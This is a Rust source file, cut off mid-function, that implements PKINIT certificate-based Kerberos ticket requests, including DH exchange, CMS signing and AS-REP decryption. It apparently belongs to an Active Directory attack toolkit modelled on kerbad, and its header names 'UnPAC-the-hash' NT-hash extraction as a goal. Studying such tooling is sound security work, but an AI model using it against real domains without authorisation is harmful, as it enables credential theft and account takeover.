//! PKINIT (RFC 4556) — certificate-based Kerberos AS-REQ.
//!
//! Flow:
//! 1. Build AuthPack (DH public value + PKAuthenticator)
//! 2. CMS sign it (PKCS#7 SignedData with SHA-1 + RSA PKCS1v15)
//! 3. Send AS-REQ with PA-PK-AS-REQ
//! 4. Decrypt AS-REP via DH shared secret → truncated key
//! 5. Extract NT hash from PAC credential info (UnPAC-the-hash)
//!
//! Reference: kerbad/pkinit.py, MS-PKCA

use rsa::pkcs1::DecodeRsaPrivateKey;
use rsa::pkcs8::DecodePrivateKey;
use rsa::RsaPrivateKey;
use sha1::{Digest as Sha1Digest, Sha1};
// sha2 not needed directly in this file
use tracing::debug;

use super::client::{self, Tgt};
use super::crypto::{self, Key};

// ── Well-known RFC 2409 DH group 2 (1024-bit MODP) ────────────────
// Microsoft's PKINIT always accepts this, no need to generate params.

const MODP_1024_P_HEX: &str = "\
FFFFFFFFFFFFFFFFC90FDAA22168C234C4C6628B80DC1CD1\
29024E088A67CC74020BBEA63B139B22514A08798E3404DD\
EF9519B3CD3A431B302B0A6DF25F14374FE1356D6D51C245\
E485B576625E7EC6F44C42E9A637ED6B0BFF5CB6F406B7ED\
EE386BFB5A899FA5AE9F24117C4B1FE649286651ECE65381\
FFFFFFFFFFFFFFFF";
const MODP_1024_G: u64 = 2;

struct DirtyDH {
    p: Vec<u8>,  // big-endian
    g: u64,
    private_key: [u8; 32],
    dh_nonce: [u8; 32],
}

impl DirtyDH {
    fn new() -> Self {
        let mut private_key = [0u8; 32];
        let mut dh_nonce = [0u8; 32];
        getrandom::fill(&mut private_key).expect("getrandom");
        getrandom::fill(&mut dh_nonce).expect("getrandom");

        let p = hex::decode(MODP_1024_P_HEX).expect("MODP hex");

        DirtyDH {
            p,
            g: MODP_1024_G,
            private_key,
            dh_nonce,
        }
    }

    /// y = g^x mod p (big-endian bytes)
    fn get_public_key(&self) -> Vec<u8> {
        use num_bigint_dig::BigUint;
        let p = BigUint::from_bytes_be(&self.p);
        let g = BigUint::from(self.g);
        let x = BigUint::from_bytes_be(&self.private_key);
        let y = g.modpow(&x, &p);
        y.to_bytes_be()
    }

    /// shared = bob^x mod p
    fn exchange(&self, bob_public: &[u8]) -> Vec<u8> {
        use num_bigint_dig::BigUint;
        let p = BigUint::from_bytes_be(&self.p);
        let x = BigUint::from_bytes_be(&self.private_key);
        let bob = BigUint::from_bytes_be(bob_public);
        let shared = bob.modpow(&x, &p);
        shared.to_bytes_be()
    }
}

// ── PKINIT AS-REQ/AS-REP ──────────────────────────────────────────

/// Obtain a TGT via PKINIT using the given certificate (DER) and private key (PKCS#8 DER).
/// Returns the TGT and optionally the NT hash extracted from the PAC.
pub async fn get_tgt_pkinit(
    cert_der: &[u8],
    privkey_der: &[u8],
    username: &str,
    domain: &str,
    kdc: &str,
) -> Result<(Tgt, Vec<u8>, Option<Vec<(String, String)>>), String> {
    let realm = domain.to_uppercase();
    debug!("PKINIT AS-REQ for {}@{}", username, realm);

    let privkey = RsaPrivateKey::from_pkcs8_der(privkey_der)
        .or_else(|_| RsaPrivateKey::from_pkcs1_der(privkey_der))
        .map_err(|e| format!("parse private key: {}", e))?;

    let dh = DirtyDH::new();

    // Build AS-REQ body (kdc-options: forwardable, renewable, renewable-ok — matching kerbad PKINIT)
    let etypes = [crypto::ETYPE_AES256_CTS, crypto::ETYPE_AES128_CTS];
    let cname_parts = [username];
    let sname_parts = ["krbtgt", &realm];

    let req_body_der = build_kdc_req_body_pkinit(&realm, &cname_parts, &sname_parts, &etypes);

    // PKAuthenticator — paChecksum = SHA1(req_body DER)
    let pa_checksum = Sha1::digest(&req_body_der);
    let pk_auth = build_pk_authenticator(&pa_checksum);

    // AuthPack (DH params + public key + nonce)
    let authpack = build_authpack(&pk_auth, &dh);

    // CMS sign the AuthPack, wrapped in ContentInfo (required by MS PKINIT)
    let signed_authpack = cms_sign(&authpack, cert_der, &privkey)?;
    let content_info = wrap_content_info(&signed_authpack);

    // PA-PK-AS-REQ: SEQUENCE { signedAuthPack [0] IMPLICIT OCTET STRING }
    let pa_pk_as_req = build_pa_pk_as_req(&content_info);

    // PA-PAC-REQUEST: request PAC inclusion (needed for UnPAC-the-hash)
    let pa_pac = encode_pa_data(128, &der_seq_v(&[der_ctx(0, &[0x01, 0x01, 0xff])]));

    // Build full AS-REQ with both PA-DATA entries
    let as_req = build_as_req(&[pa_pac, encode_pa_data(16, &pa_pk_as_req)], &req_body_der);
    debug!("PKINIT AS-REQ: {} bytes", as_req.len());

    // Send to KDC
    let resp = client::kdc_exchange_pub(kdc, 88, &as_req).await?;

    // Parse AS-REP
    let (enc_part, padata, ticket_der, cname_rep, crealm_rep) = parse_as_rep(&resp)?;

    // Extract PA-PK-AS-REP from padata
    let pk_as_rep = find_padata(&padata, 17) // PA-PK-AS-REP = 17
        .ok_or("PA-PK-AS-REP not found in AS-REP")?;

    // Parse DHRepInfo
    let (dh_signed_data, server_nonce) = parse_dh_rep_info(&pk_as_rep)?;

    // Extract KDC's DH public key from the CMS SignedData
    let kdc_pubkey = parse_kdc_dh_key_info(&dh_signed_data)?;
    debug!("KDC DH public key: {} bytes", kdc_pubkey.len());

    // DH exchange → shared secret
    let shared_key = dh.exchange(&kdc_pubkey);
    debug!("DH shared key: {} bytes", shared_key.len());

    // Derive session key: fullKey = shared_key || client_nonce || server_nonce
    let mut full_key = shared_key;
    full_key.extend_from_slice(&dh.dh_nonce);
    if let Some(ref sn) = server_nonce {
        full_key.extend_from_slice(sn);
    }

    // Parse enc-part etype
    let (etype, cipher) = parse_encrypted_data(&enc_part)?;
    debug!("AS-REP enc-part: etype={}, cipher={} bytes", etype, cipher.len());

    let key_size = match etype {
        17 => 16, // AES128
        18 => 32, // AES256
        _ => return Err(format!("Unsupported PKINIT enc-part etype: {}", etype)),
    };

    let truncated_key = truncate_key(&full_key, key_size);
    debug!("Truncated key ({} bytes): {}", truncated_key.len(), hex::encode(&truncated_key));

    let key = Key::new(etype, truncated_key.clone());
    let plain = crypto::krb_decrypt(&key, 3, &cipher)?; // key usage 3 = AS-REP encrypted part
    debug!("Decrypted AS-REP enc-part: {} bytes", plain.len());

    // Parse EncASRepPart to get the session key
    let (session_etype, session_key_bytes) = parse_enc_kdc_rep_part(&plain)?;
    debug!("PKINIT session key: etype={}, {} bytes", session_etype, session_key_bytes.len());

    // Build the Tgt
    let ticket = picky_asn1_der::from_bytes(&ticket_der)
        .map_err(|e| format!("parse ticket: {}", e))?;
    let cname = client::principal_name_pub(1, &cname_parts)?;

    let tgt = Tgt {
        ticket,
        session_key: Key::new(session_etype, session_key_bytes),
        cname,
        crealm: crealm_rep.unwrap_or(realm),
    };

    Ok((tgt, truncated_key, None))
}

// ── DER construction helpers ──────────────────────────────────────

fn der_tag(tag: u8, content: &[u8]) -> Vec<u8> {
    let mut out = vec![tag];
    der_push_len(content.len(), &mut out);
    out.extend_from_slice(content);
    out
}

fn der_seq(items: &[&[u8]]) -> Vec<u8> {
    let content: Vec<u8> = items.iter().flat_map(|i| i.iter().copied()).collect();
    der_tag(0x30, &content)
}

fn der_seq_v(items: &[Vec<u8>]) -> Vec<u8> {
    let content: Vec<u8> = items.iter().flat_map(|i| i.iter().copied()).collect();
    der_tag(0x30, &content)
}

fn der_int(val: &[u8]) -> Vec<u8> {
    if !val.is_empty() && val[0] & 0x80 != 0 {
        let mut c = vec![0x00];
        c.extend_from_slice(val);
        der_tag(0x02, &c)
    } else {
        der_tag(0x02, val)
    }
}

fn der_int_i32(v: i32) -> Vec<u8> {
    let b = v.to_be_bytes();
    let start = b.iter().position(|&x| x != 0 && x != 0xff).unwrap_or(3);
    let slice = &b[start..];
    if slice.is_empty() {
        der_tag(0x02, &[0])
    } else if v >= 0 && slice[0] & 0x80 != 0 {
        let mut c = vec![0x00];
        c.extend_from_slice(slice);
        der_tag(0x02, &c)
    } else {
        der_tag(0x02, slice)
    }
}

fn der_oid(oid: &[u8]) -> Vec<u8> {
    der_tag(0x06, oid)
}

fn der_octet(data: &[u8]) -> Vec<u8> {
    der_tag(0x04, data)
}

fn der_bit(data: &[u8]) -> Vec<u8> {
    let mut c = vec![0x00];
    c.extend_from_slice(data);
    der_tag(0x03, &c)
}

fn der_ctx(tag_num: u8, content: &[u8]) -> Vec<u8> {
    der_tag(0xa0 | tag_num, content)
}

fn der_implicit(tag_num: u8, content: &[u8]) -> Vec<u8> {
    der_tag(0x80 | tag_num, content)
}

fn der_gen_string(s: &str) -> Vec<u8> {
    der_tag(0x1b, s.as_bytes())
}

fn der_gen_time(s: &str) -> Vec<u8> {
    der_tag(0x18, s.as_bytes())
}

fn der_push_len(len: usize, out: &mut Vec<u8>) {
    if len < 0x80 {
        out.push(len as u8);
    } else if len < 0x100 {
        out.push(0x81);
        out.push(len as u8);
    } else if len < 0x10000 {
        out.push(0x82);
        out.push((len >> 8) as u8);
        out.push(len as u8);
    } else {
        out.push(0x83);
        out.push((len >> 16) as u8);
        out.push((len >> 8) as u8);
        out.push(len as u8);
    }
}

fn now_gen_time() -> String {
    let secs = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64;
    let days = secs.div_euclid(86400);
    let tod = secs.rem_euclid(86400);
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = (y + i64::from(m <= 2)) as u32;
    format!(
        "{:04}{:02}{:02}{:02}{:02}{:02}Z",
        year, m, d, tod / 3600, (tod % 3600) / 60, tod % 60
    )
}

fn now_microseconds() -> u32 {
    let dur = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap();
    dur.subsec_micros()
}

// ── KDC-REQ-BODY ──────────────────────────────────────────────────

fn build_kdc_req_body(realm: &str, cname: &[&str], sname: &[&str], etypes: &[i32]) -> Vec<u8> {
    // kdc-options [0] BIT STRING (forwardable, renewable, proxiable, canonicalize)
    let opts = der_ctx(0, &der_bit(&[0x40, 0x81, 0x00, 0x10]));

    // cname [1] PrincipalName { name-type=10 (MS_PRINCIPAL), name-string }
    let cname_strings: Vec<Vec<u8>> = cname.iter().map(|s| der_gen_string(s)).collect();
    let cname_der = der_ctx(1, &der_seq_v(&[
        der_ctx(0, &der_int_i32(1)), // NT-PRINCIPAL
        der_ctx(1, &der_seq_v(&cname_strings)),
    ]));

    // realm [2] Realm
    let realm_der = der_ctx(2, &der_gen_string(realm));

    // sname [3] PrincipalName { name-type=2 (SRV_INST) }
    let sname_strings: Vec<Vec<u8>> = sname.iter().map(|s| der_gen_string(s)).collect();
    let sname_der = der_ctx(3, &der_seq_v(&[
        der_ctx(0, &der_int_i32(2)), // NT-SRV-INST
        der_ctx(1, &der_seq_v(&sname_strings)),
    ]));

    // till [5] KerberosTime
    let till = der_ctx(5, &der_gen_time("20370913024805Z"));

    // nonce [7] INTEGER
    let mut nonce_bytes = [0u8; 4];
    getrandom::fill(&mut nonce_bytes).expect("getrandom");
    nonce_bytes[0] &= 0x7f;
    let nonce = der_ctx(7, &der_int(&nonce_bytes));

    // etype [8] SEQUENCE OF INTEGER
    let etype_ders: Vec<Vec<u8>> = etypes.iter().map(|&e| der_int_i32(e)).collect();
    let etypes_der = der_ctx(8, &der_seq_v(&etype_ders));

    der_seq_v(&[opts, cname_der, realm_der, sname_der, till, nonce, etypes_der])
}

// ── PKAuthenticator ───────────────────────────────────────────────

fn build_pk_authenticator(req_body_hash: &[u8]) -> Vec<u8> {
    // PKAuthenticator ::= SEQUENCE {
    //   cusec [0] INTEGER,
    //   ctime [1] KerberosTime,
    //   nonce [2] INTEGER,
    //   paChecksum [3] OCTET STRING OPTIONAL
    // }
    let cusec = der_ctx(0, &der_int_i32(now_microseconds() as i32));
    let ctime = der_ctx(1, &der_gen_time(&now_gen_time()));
    let mut nonce = [0u8; 4];
    getrandom::fill(&mut nonce).expect("getrandom");
    nonce[0] &= 0x7f;
    let nonce_der = der_ctx(2, &der_int(&nonce));
    let checksum = der_ctx(3, &der_octet(req_body_hash));

    der_seq_v(&[cusec, ctime, nonce_der, checksum])
}

// ── AuthPack ──────────────────────────────────────────────────────

fn build_authpack(pk_auth: &[u8], dh: &DirtyDH) -> Vec<u8> {
    // AuthPack ::= SEQUENCE {
    //   pkAuthenticator [0] PKAuthenticator,
    //   clientPublicValue [1] SubjectPublicKeyInfo OPTIONAL,
    //   clientDHNonce [3] OCTET STRING OPTIONAL
    // }

    let pk_auth_der = der_ctx(0, pk_auth);

    // SubjectPublicKeyInfo { algorithm: DH, subjectPublicKey: BIT STRING(DH pub) }
    let dh_oid: &[u8] = &[0x2a, 0x86, 0x48, 0xce, 0x3e, 0x02, 0x01]; // 1.2.840.10046.2.1
    let dh_params = build_dh_params(dh);
    let alg_id = der_seq_v(&[der_oid(dh_oid), dh_params]);

    let pub_key = dh.get_public_key();
    let pub_key_int = der_int(&pub_key);
    let spki = der_seq_v(&[alg_id, der_bit(&pub_key_int)]);
    let client_pub = der_ctx(1, &spki);

    let client_nonce = der_ctx(3, &der_octet(&dh.dh_nonce));

    der_seq_v(&[pk_auth_der, client_pub, client_nonce])
}

fn build_dh_params(dh: &DirtyDH) -> Vec<u8> {
    // DHParameters ::= SEQUENCE { p INTEGER, g INTEGER, q INTEGER }
    // q = 0 (mandatory but unused, matches kerbad)
    let g_bytes = dh.g.to_be_bytes();
    let g_trimmed = match g_bytes.iter().position(|&b| b != 0) {
        Some(pos) => &g_bytes[pos..],
        None => &[0u8],
    };
    der_seq_v(&[
        der_int(&dh.p),
        der_int(g_trimmed),
        der_int(&[0]), // q = 0
    ])
}

// ── CMS SignedData ────────────────────────────────────────────────

fn cms_sign(authpack: &[u8], cert_der: &[u8], privkey: &RsaPrivateKey) -> Result<Vec<u8>, String> {
    use rsa::pkcs1v15::SigningKey;
    use rsa::signature::SignatureEncoding;
    use sha1::Sha1 as Sha1Hash;

    // Parse certificate to extract issuer and serial number
    let (issuer_der, serial_der) = extract_issuer_serial(cert_der)?;

    // SHA-1 OID = 1.3.14.3.2.26 with NULL parameter
    let sha1_oid: &[u8] = &[0x2b, 0x0e, 0x03, 0x02, 0x1a];
    let digest_alg = der_seq_v(&[der_oid(sha1_oid), vec![0x05, 0x00]]);

    // EncapsulatedContentInfo { contentType = 1.3.6.1.5.2.3.1 (pkinit-authData), content = authpack }
    let pkinit_oid: &[u8] = &[0x2b, 0x06, 0x01, 0x05, 0x02, 0x03, 0x01]; // 1.3.6.1.5.2.3.1
    let encap = der_seq_v(&[
        der_oid(pkinit_oid),
        der_ctx(0, &der_octet(authpack)),
    ]);

    // SignedAttrs
    let content_type_attr = der_seq_v(&[
        der_oid(&[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x09, 0x03]), // 1.2.840.113549.1.9.3 contentType
        der_tag(0x31, &der_oid(pkinit_oid)),
    ]);
    let message_digest = Sha1::digest(authpack);
    let message_digest_attr = der_seq_v(&[
        der_oid(&[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x09, 0x04]), // 1.2.840.113549.1.9.4 messageDigest
        der_tag(0x31, &der_octet(&message_digest)),
    ]);

    // Encode signed_attrs as SET for DER encoding and signature
    let signed_attrs_set = der_tag(0x31, &[content_type_attr.clone(), message_digest_attr.clone()].concat());

    // Sign the DER-encoded signed_attrs (as SET OF, not [0] IMPLICIT)
    use rsa::signature::Signer;
    let signing_key = SigningKey::<Sha1Hash>::new(privkey.clone());
    let signature: rsa::pkcs1v15::Signature = signing_key.sign(&signed_attrs_set);
    let sig_bytes = signature.to_vec();

    // IssuerAndSerialNumber
    let sid = der_seq_v(&[issuer_der, serial_der]);

    // rsaEncryption OID (1.2.840.113549.1.1.1) — this is what kerbad uses
    let rsa_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x01, 0x01];
    let sig_alg = der_seq_v(&[der_oid(rsa_oid), vec![0x05, 0x00]]);

    // SignerInfo
    let signer_info = der_seq_v(&[
        der_int(&[1]), // version = 1
        sid,
        digest_alg.clone(),
        der_ctx(0, &[content_type_attr, message_digest_attr].concat()), // signedAttrs [0] IMPLICIT SET (constructed)
        sig_alg,
        der_octet(&sig_bytes),
    ]);

    // SignedData
    let signed_data = der_seq_v(&[
        der_int(&[3]), // version = 3
        der_tag(0x31, &digest_alg), // digestAlgorithms SET OF
        encap,
        der_ctx(0, cert_der), // certificates [0] IMPLICIT SET OF Certificate (constructed)
        der_tag(0x31, &signer_info), // signerInfos SET OF
    ]);

    Ok(signed_data)
}

fn extract_issuer_serial(cert_der: &[u8]) -> Result<(Vec<u8>, Vec<u8>), String> {
    // Certificate → TBSCertificate → { version[0], serialNumber, sigAlg, issuer, ... }
    let (_, cert_content) = tlv_parse(cert_der)?;
    let (_, tbs) = tlv_parse(cert_content)?;

    let mut pos = 0;
    let mut serial_der = Vec::new();
    let mut field_idx = 0;

    while pos < tbs.len() {
        let (tag, val, consumed) = tlv_at(tbs, pos)?;
        match field_idx {
            0 if tag == 0xa0 => { /* version [0], skip */ }
            0 | 1 if tag == 0x02 => {
                // serialNumber (might be first if no explicit version)
                serial_der = tbs[pos..pos + consumed].to_vec();
                field_idx = 2;
                pos += consumed;
                continue;
            }
            2 => { /* signature algorithm, skip */ }
            3 => {
                // issuer Name
                let issuer_der = tbs[pos..pos + consumed].to_vec();
                return Ok((issuer_der, serial_der));
            }
            _ => {}
        }
        field_idx += 1;
        pos += consumed;
    }

    Err("Could not find issuer/serial in certificate".into())
}

// ── PA-PK-AS-REQ wrapping ─────────────────────────────────────────

fn build_pa_pk_as_req(signed_authpack: &[u8]) -> Vec<u8> {
    // PA-PK-AS-REQ ::= SEQUENCE { signedAuthPack [0] IMPLICIT OCTET STRING }
    // But Microsoft wraps it oddly:
    //   30 <len> 80 <len> <SignedData>
    // The [0] IMPLICIT is a constructed context tag containing the signed data
    let inner = der_implicit(0, signed_authpack);
    der_seq_v(&[inner])
}

fn encode_pa_data(pa_type: i32, pa_value: &[u8]) -> Vec<u8> {
    // PA-DATA ::= SEQUENCE { padata-type [1] INTEGER, padata-value [2] OCTET STRING }
    der_seq_v(&[
        der_ctx(1, &der_int_i32(pa_type)),
        der_ctx(2, &der_octet(pa_value)),
    ])
}

fn build_as_req(pa_datas: &[Vec<u8>], req_body: &[u8]) -> Vec<u8> {
    // AS-REQ = [APPLICATION 10] KDC-REQ
    // KDC-REQ ::= SEQUENCE { pvno[1], msg-type[2], padata[3], req-body[4] }
    // The APPLICATION tag wraps a SEQUENCE (the KDC-REQ)
    let kdc_req = der_seq_v(&[
        der_ctx(1, &der_int(&[5])),   // pvno = 5
        der_ctx(2, &der_int(&[10])),  // msg-type = 10 (AS-REQ)
        der_ctx(3, &der_seq_v(pa_datas)),  // padata SEQUENCE OF PA-DATA
        der_ctx(4, req_body),         // req-body
    ]);
    der_tag(0x6a, &kdc_req)
}

/// Wrap SignedData in a ContentInfo envelope (required by Microsoft's PKINIT)
fn wrap_content_info(signed_data: &[u8]) -> Vec<u8> {
    // ContentInfo ::= SEQUENCE { contentType OID, content [0] EXPLICIT ANY }
    // contentType = 1.2.840.113549.1.7.2 (signedData)
    let signed_data_oid: &[u8] = &[0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x07, 0x02];
    der_seq_v(&[
        der_oid(signed_data_oid),
        der_ctx(0, signed_data),
    ])
}

/// KDC-REQ-BODY for PKINIT (uses different kdc-options than password auth)
fn build_kdc_req_body_pkinit(realm: &str, cname: &[&str], sname: &[&str], etypes: &[i32]) -> Vec<u8> {
    // kdc-options: forwardable(1), renewable(8), renewable-ok(27)
    // Bit 1 = 0x40, Bit 8 = 0x00_80, Bit 27 = 0x00_00_00_10
    // As a 32-bit big-endian: 0x40800010
    let opts = der_ctx(0, &der_bit(&[0x40, 0x80, 0x00, 0x10]));

    // cname [1] PrincipalName { name-type=1 (NT-PRINCIPAL) }
    let cname_strings: Vec<Vec<u8>> = cname.iter().map(|s| der_gen_string(s)).collect();
    let cname_der = der_ctx(1, &der_seq_v(&[
        der_ctx(0, &der_int_i32(1)),
        der_ctx(1, &der_seq_v(&cname_strings)),
    ]));

    // realm [2]
    let realm_der = der_ctx(2, &der_gen_string(realm));

    // sname [3] PrincipalName { name-type=2 (SRV-INST) }
    let sname_strings: Vec<Vec<u8>> = sname.iter().map(|s| der_gen_string(s)).collect();
    let sname_der = der_ctx(3, &der_seq_v(&[
        der_ctx(0, &der_int_i32(2)),
        der_ctx(1, &der_seq_v(&sname_strings)),
    ]));

    // till [5] — 1 day from now (matching kerbad)
    let till = der_ctx(5, &der_gen_time("20370913024805Z"));

    // rtime [6] — same as till
    let rtime = der_ctx(6, &der_gen_time("20370913024805Z"));

    // nonce [7]
    let mut nonce_bytes = [0u8; 4];
    getrandom::fill(&mut nonce_bytes).expect("getrandom");
    nonce_bytes[0] &= 0x7f;
    let nonce = der_ctx(7, &der_int(&nonce_bytes));

    // etype [8]
    let etype_ders: Vec<Vec<u8>> = etypes.iter().map(|&e| der_int_i32(e)).collect();
    let etypes_der = der_ctx(8, &der_seq_v(&etype_ders));

    der_seq_v(&[opts, cname_der, realm_der, sname_der, till, rtime, nonce, etypes_der])
}

// ── AS-REP parsing ────────────────────────────────────────────────

/// Returns (enc_part_der, padata_list, ticket_der, cname, crealm)
fn parse_as_rep(resp: &[u8]) -> Result<(Vec<u8>, Vec<Vec<u8>>, Vec<u8>, Vec<String>, Option<String>), String> {
    // AS-REP = [APPLICATION 11] SEQUENCE { pvno[0], msg-type[1], padata[2]?, crealm[3], cname[4], ticket[5], enc-part[6] }
    let (tag, outer) = tlv_parse(resp)?;
    if tag != 0x6b {
        // Maybe it's a KRB-ERROR
        if tag == 0x7e {
            let (_, err_seq) = tlv_parse(outer)?;
            let error_code = find_context_int(err_seq, 6);
            // Try to extract e-text [8] and e-data [9]
            let mut etext = String::new();
            let mut pos = 0;
            while pos < err_seq.len() {
                if let Ok((t, v, c)) = tlv_at(err_seq, pos) {
                    if t == 0xa8 { // e-text [8]
                        if let Ok((_, s)) = tlv_parse(v) {
                            etext = String::from_utf8_lossy(s).to_string();
                        }
                    }
                    pos += c;
                } else { break; }
            }
            if etext.is_empty() {
                return Err(format!("KDC error {}", error_code));
            }
            return Err(format!("KDC error {}: {}", error_code, etext));
        }
        return Err(format!("Expected AS-REP (0x6b), got 0x{:02x}", tag));
    }

    let (_, seq) = tlv_parse(outer)?;
    let mut padata = Vec::new();
    let mut ticket_der = Vec::new();
    let mut enc_part_der = Vec::new();
    let mut crealm = None;
    let cname_parts = Vec::new();

    let mut pos = 0;
    while pos < seq.len() {
        let (tag, val, consumed) = tlv_at(seq, pos)?;
        match tag {
            0xa2 => {
                // padata [2] SEQUENCE OF PA-DATA (optional for some KDCs)
                // But in PKINIT case, it may be [2] for padata or msg-type overlap...
                // Need to check if val parses as SEQUENCE OF PA-DATA or as INTEGER
                // padata is a SEQUENCE OF SEQUENCE
                let (inner_tag, _) = tlv_parse(val)?;
                if inner_tag == 0x30 {
                    // It's padata
                    let (_, pa_seq) = tlv_parse(val)?;
                    let mut ppos = 0;
                    while ppos < pa_seq.len() {
                        let (_, pa_entry, pc) = tlv_at(pa_seq, ppos)?;
                        padata.push(pa_entry.to_vec());
                        ppos += pc;
                    }
                }
            }
            0xa3 => {
                // crealm [3]
                let (_, realm_val) = tlv_parse(val)?;
                crealm = Some(String::from_utf8_lossy(realm_val).to_string());
            }
            0xa4 => {
                // cname [4] PrincipalName
                // Skip for now, use what we sent
            }
            0xa5 => {
                // ticket [5]
                ticket_der = val.to_vec();
            }
            0xa6 => {
                // enc-part [6]
                enc_part_der = val.to_vec();
            }
            _ => {}
        }
        pos += consumed;
    }

    if ticket_der.is_empty() || enc_part_der.is_empty() {
        return Err("AS-REP missing ticket or enc-part".into());
    }

    Ok((enc_part_der, padata, ticket_der, cname_parts, crealm))
}

fn find_padata(padata_list: &[Vec<u8>], target_type: i32) -> Option<Vec<u8>> {
    for pa in padata_list {
        // PA-DATA: SEQUENCE { [1] INTEGER type, [2] OCTET STRING value }
        let mut pos = 0;
        let mut pa_type = 0i32;
        let mut pa_value = Vec::new();
        while pos < pa.len() {
            if let Ok((tag, val, consumed)) = tlv_at(pa, pos) {
                match tag {
                    0xa1 => {
                        if let Ok((_, int_bytes)) = tlv_parse(val) {
                            pa_type = parse_der_int(int_bytes);
                        }
                    }
                    0xa2 => {
                        if let Ok((_, oct_bytes)) = tlv_parse(val) {
                            pa_value = oct_bytes.to_vec();
                        }
                    }
                    _ => {}
                }
                pos += consumed;
            } else {
                break;
            }
        }
        if pa_type == target_type {
            return Some(pa_value);
        }
    }
    None
}

fn parse_dh_rep_info(data: &[u8]) -> Result<(Vec<u8>, Option<Vec<u8>>), String> {
    // PA-PK-AS-REP CHOICE { dhInfo [0] DHRepInfo }
    // DHRepInfo ::= SEQUENCE { dhSignedData [0] IMPLICIT OCTET STRING, serverDHNonce [1] OPTIONAL }
    let (tag, outer) = tlv_parse(data)?;
    // Should be [0] CONSTRUCTED (0xa0)
    let content = if tag == 0xa0 {
        let (_, seq) = tlv_parse(outer)?;
        seq
    } else {
        // Maybe already the SEQUENCE
        let (_, seq) = tlv_parse(data)?;
        seq
    };

    let mut dh_signed = Vec::new();
    let mut server_nonce = None;
    let mut pos = 0;
    while pos < content.len() {
        let (tag, val, consumed) = tlv_at(content, pos)?;
        match tag {
            0x80 => dh_signed = val.to_vec(), // [0] IMPLICIT
            0xa1 => {
                let (_, nonce) = tlv_parse(val)?;
                server_nonce = Some(nonce.to_vec());
            }
            _ => {}
        }
        pos += consumed;
    }

    if dh_signed.is_empty() {
        return Err("No dhSignedData in DHRepInfo".into());
    }

    Ok((dh_signed, server_nonce))
}

fn parse_kdc_dh_key_info(signed_data_der: &[u8]) -> Result<Vec<u8>, String> {
    // The input may be ContentInfo (SEQUENCE { OID, [0] SignedData }) or bare SignedData
    // Unwrap ContentInfo if present
    let (_, outer_seq) = tlv_parse(signed_data_der)?;
    let sd_seq = {
        let (first_tag, _, _) = tlv_at(outer_seq, 0)?;
        if first_tag == 0x06 {
            // ContentInfo: OID + [0] { SignedData }
            let mut ci_pos = 0;
            let mut sd = &[][..];
            while ci_pos < outer_seq.len() {
                let (t, v, c) = tlv_at(outer_seq, ci_pos)?;
                if t == 0xa0 {
                    let (_, inner) = tlv_parse(v)?;
                    sd = inner;
                }
                ci_pos += c;
            }
            if sd.is_empty() { return Err("Empty ContentInfo content".into()); }
            sd
        } else {
            outer_seq
        }
    };

    // CMS SignedData → encapContentInfo → content → KDCDHKeyInfo → subjectPublicKey
    // Walk to encapContentInfo (3rd field after version, digestAlgorithms)
    let mut pos = 0;
    let mut field = 0;
    let mut encap_content = Vec::new();
    while pos < sd_seq.len() {
        let (tag, val, consumed) = tlv_at(sd_seq, pos)?;
        if field == 2 && tag == 0x30 {
            // encapContentInfo SEQUENCE { contentType OID, content [0] }
            let mut epos = 0;
            while epos < val.len() {
                let (etag, eval, econsumed) = tlv_at(val, epos)?;
                if etag == 0xa0 {
                    // [0] EXPLICIT → OCTET STRING
                    let (_, oct) = tlv_parse(eval)?;
                    encap_content = oct.to_vec();
                }
                epos += econsumed;
            }
        }
        field += 1;
        pos += consumed;
    }

    if encap_content.is_empty() {
        return Err("No encapContentInfo content in SignedData".into());
    }

    // KDCDHKeyInfo ::= SEQUENCE { subjectPublicKey [0] BIT STRING, nonce [1] INTEGER, ... }
    let (_, kdc_info) = tlv_parse(&encap_content)?;
    let mut kpos = 0;
    while kpos < kdc_info.len() {
        let (tag, val, consumed) = tlv_at(kdc_info, kpos)?;
        if tag == 0xa0 {
            // [0] BIT STRING → INTEGER inside
            let (_, bit_string) = tlv_parse(val)?;
            // BIT STRING has a leading byte for unused bits
            if bit_string.len() > 1 && bit_string[0] == 0x00 {
                // The content is a DER INTEGER
                let (int_tag, int_val) = tlv_parse(&bit_string[1..])?;
                if int_tag == 0x02 {
                    // Strip leading zero if present
                    let key = if !int_val.is_empty() && int_val[0] == 0x00 {
                        &int_val[1..]
                    } else {
                        int_val
                    };
                    return Ok(key.to_vec());
                }
            }
            // Fallback: try parsing the whole thing as a bit string with an integer
            return Ok(bit_string[1..].to_vec());
        }
        kpos += consumed;
    }

    Err("No subjectPublicKey in KDCDHKeyInfo".into())
}

fn parse_encrypted_data(data: &[u8]) -> Result<(i32, Vec<u8>), String> {
    // EncryptedData ::= SEQUENCE { etype [0] INTEGER, kvno [1] OPTIONAL, cipher [2] OCTET STRING }
    let (_, seq) = tlv_parse(data)?;
    let mut etype = 0i32;
    let mut cipher = Vec::new();
    let mut pos = 0;
    while pos < seq.len() {
        let (tag, val, consumed) = tlv_at(seq, pos)?;
        match tag {
            0xa0 => {
                let (_, int_bytes) = tlv_parse(val)?;
                etype = parse_der_int(int_bytes);
            }
            0xa2 => {
                let (_, oct) = tlv_parse(val)?;
                cipher = oct.to_vec();
            }
            _ => {}
        }
        pos += consumed;
    }
    Ok((etype, cipher))
}

fn parse_enc_kdc_rep_part(data: &[u8]) -> Result<(i32, Vec<u8>), String> {
    // EncASRepPart [APPLICATION 25] or EncTGSRepPart [APPLICATION 26]
    let (tag, outer) = tlv_parse(data)?;
    let seq = if tag == 0x79 || tag == 0x7a {
        let (_, s) = tlv_parse(outer)?;
        s
    } else if tag == 0x30 {
        outer
    } else {
